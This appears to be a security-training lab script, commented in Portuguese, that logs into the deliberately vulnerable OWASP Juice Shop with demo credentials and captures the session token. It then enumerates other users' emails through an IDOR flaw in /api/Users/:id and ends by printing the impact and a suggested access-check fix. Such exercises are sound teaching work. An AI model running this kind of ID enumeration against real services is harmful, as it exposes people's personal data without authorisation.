#!/usr/bin/env bash
# IDOR / Broken Access Control — OWASP A01
# docker exec -it lab-kali bash -c "bash /opt/scripts/idor-exercise.sh"
TARGET="${TARGET_URL:-http://juiceshop:3000}"
OUT="/opt/deliverables/idor"; mkdir -p "$OUT"
echo "═══ IDOR — OWASP A01:2021 ═══"

echo "[1/3] Login e captura do token..."
TOKEN=$(curl -s -X POST "$TARGET/rest/user/login" \
  -H "Content-Type: application/json" \
  -d '{"email":"customer@juice-sh.op","password":"customer"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin).get('authentication',{}).get('token','ERRO'))" 2>/dev/null)
[[ "$TOKEN" == "ERRO" ]] && { echo "Login falhou."; exit 1; }
echo "  Token capturado: ${TOKEN:0:30}..."

echo "[2/3] Enumerando usuários via IDOR em /api/Users/:id..."
echo "ID | Email" > "$OUT/users.txt"
for i in {1..15}; do
  RESP=$(curl -s "http://juiceshop:3000/api/Users/$i" -H "Authorization: Bearer $TOKEN")
  EMAIL=$(echo "$RESP" | python3 -c "import sys,json; print(json.load(sys.stdin).get('data',{}).get('email',''))" 2>/dev/null)
  [[ -n "$EMAIL" ]] && echo "  User $i → $EMAIL" && echo "$i | $EMAIL" >> "$OUT/users.txt"
done

echo ""
echo "[3/3] Análise..."
COUNT=$(wc -l < "$OUT/users.txt")
echo "  Total de usuários expostos: $COUNT"
echo ""
echo "  IMPACTO: qualquer usuário autenticado pode"
echo "  enumerar TODOS os outros usuários do sistema."
echo "  CWE-284 | OWASP A01:2021 — Broken Access Control"
echo ""
echo "  CORREÇÃO:"
echo "    // Verificar se o ID requisitado == ID do token"
echo "    if (req.user.id !== parseInt(req.params.id)) {"
echo "      return res.status(403).json({error: 'Forbidden'});"
echo "    }"
echo "═══ Resultados em: $OUT/ ═══"
